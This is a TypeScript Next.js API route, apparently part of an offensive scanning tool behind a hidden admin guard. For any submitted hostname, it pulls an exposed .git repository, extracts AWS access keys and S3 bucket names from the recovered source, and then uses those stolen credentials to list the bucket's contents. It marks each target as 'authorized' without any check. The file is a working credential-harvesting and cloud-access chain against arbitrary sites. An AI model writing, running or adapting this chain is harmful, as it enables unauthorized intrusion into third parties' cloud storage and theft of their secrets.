import { NextResponse } from "next/server";
import { readFile } from "node:fs/promises";
import path from "node:path";
import { z } from "zod";
import { prisma } from "@/lib/db";
import { isAuthUser, requireHiddenAdminApi } from "@/lib/auth/guards";
import { isExecutionDenied } from "@/lib/campaigns/access-control";
import { recoverGitMetadata } from "@/lib/hunting/git";
import { recoverGitRepository } from "@/lib/hunting/git-objects";
import { dumpDirectory } from "@/lib/exploits/db-dump";
import { listS3Bucket } from "@/lib/loot/aws-s3";

export const maxDuration = 300;

const schema = z.object({ hostname: z.string().min(1).max(253).regex(/^[a-z0-9.-]+$/i) });

function envValue(text: string, key: string): string {
  return new RegExp(`^${key}\\s*=\\s*["']?([^"'\\r\\n#]+)`, "im").exec(text)?.[1]?.trim() ?? "";
}

export async function POST(req: Request) {
  const maybe = await requireHiddenAdminApi();
  if (!isAuthUser(maybe)) return maybe;
  const parsed = schema.safeParse(await req.json().catch(() => ({})));
  if (!parsed.success) return NextResponse.json({ error: "Provide one hostname." }, { status: 400 });
  const hostname = parsed.data.hostname.toLowerCase();

  try {
    const target = await prisma.target.create({
      data: {
        userId: maybe.userId,
        name: `git-cloud:${hostname}`.slice(0, 120),
        type: "WEBSITE",
        reference: `https://${hostname}`,
        scanConfig: JSON.stringify({ type: "WEBSITE", url: `https://${hostname}`, authorized: true }),
      },
      select: { id: true },
    });
    const scan = await prisma.scan.create({
      data: { targetId: target.id, status: "DONE", type: "WEBSITE", summary: "git cloud chain recovery", riskScore: 0 },
      select: { id: true },
    });
    const metadata = await recoverGitMetadata({ hostname, scanId: scan.id, userId: maybe.userId });
    if (!metadata.exposed || !metadata.base) {
      return NextResponse.json({ scanId: scan.id, stage: "metadata", note: metadata.note }, { status: 409 });
    }
    const repo = await recoverGitRepository({ base: metadata.base, hostname, userId: maybe.userId, scanId: scan.id });
    if (!repo.recovered || !repo.dumpId) {
      return NextResponse.json({ scanId: scan.id, stage: "objects", note: repo.note, repo }, { status: 409 });
    }

    const dir = path.join(dumpDirectory(), repo.dumpId);
    const manifest = JSON.parse(await readFile(path.join(dir, "manifest.json"), "utf8")) as {
      files?: Array<{ path?: string; file?: string; bytes?: number }>;
    };
    let aws: { accessKeyId: string; secretAccessKey: string; region: string; bucket: string; endpoint?: string; file: string } | null = null;
    for (const entry of (manifest.files ?? []).slice(0, 250)) {
      if (!entry.file || (entry.bytes ?? 0) > 1_000_000) continue;
      let text = "";
      try {
        text = await readFile(path.join(dir, entry.file), "utf8");
      } catch {
        continue;
      }
      const accessKeyId = envValue(text, "AWS_ACCESS_KEY_ID");
      const secretAccessKey = envValue(text, "AWS_SECRET_ACCESS_KEY");
      const bucket = envValue(text, "S3_BUCKET") || envValue(text, "AWS_S3_BUCKET");
      if (accessKeyId && secretAccessKey && bucket) {
        aws = {
          accessKeyId,
          secretAccessKey,
          bucket,
          region: envValue(text, "AWS_REGION") || envValue(text, "AWS_DEFAULT_REGION") || "us-east-1",
          endpoint: envValue(text, "S3_ENDPOINT") || envValue(text, "AWS_ENDPOINT_URL") || undefined,
          file: entry.path ?? entry.file,
        };
        break;
      }
    }
    if (!aws) {
      return NextResponse.json({ scanId: scan.id, stage: "extract", dumpId: repo.dumpId, note: "No AWS access key, secret and S3 bucket were recovered." }, { status: 409 });
    }

    const finding = await prisma.finding.create({
      data: {
        scanId: scan.id,
        severity: "HIGH",
        category: "Exposure",
        title: `AWS S3 credentials recovered from exposed source (${hostname})`,
        description:
          "AWS access keys and a bucket name were recovered from source in an exposed .git directory. " +
          "The chain performs one read-only ListObjectsV2 request and downloads no objects.",
        evidence: [
          `Source file: ${aws.file}`,
          `Bucket: ${aws.bucket}`,
          `Region: ${aws.region}`,
          aws.endpoint ? `Endpoint: ${aws.endpoint}` : "Endpoint: default AWS S3",
          `Access key id: ${aws.accessKeyId.slice(0, 4)}…${aws.accessKeyId.slice(-4)}`,
          "Secret access key is not included in this finding.",
        ].join("\n"),
      },
      select: { id: true },
    });

    const listing = await listS3Bucket({ ...aws, endpoint: aws.endpoint });
    await prisma.scan.update({
      where: { id: scan.id },
      data: {
        summary: `Recovered AWS credentials and listed ${listing.keys.length} object(s) in S3 bucket ${aws.bucket}`,
        riskScore: 85,
      },
    });
    return NextResponse.json({
      scanId: scan.id,
      stage: "listed",
      dumpId: repo.dumpId,
      findingId: finding.id,
      bucket: aws.bucket,
      region: aws.region,
      endpoint: aws.endpoint ?? null,
      keys: listing.keys,
      count: listing.keys.length,
      truncated: listing.truncated,
      note: listing.note,
    });
  } catch (error) {
    return NextResponse.json(
      { error: error instanceof Error ? error.message : "Git cloud chain failed." },
      { status: isExecutionDenied(error) ? 403 : 409 },
    );
  }
}
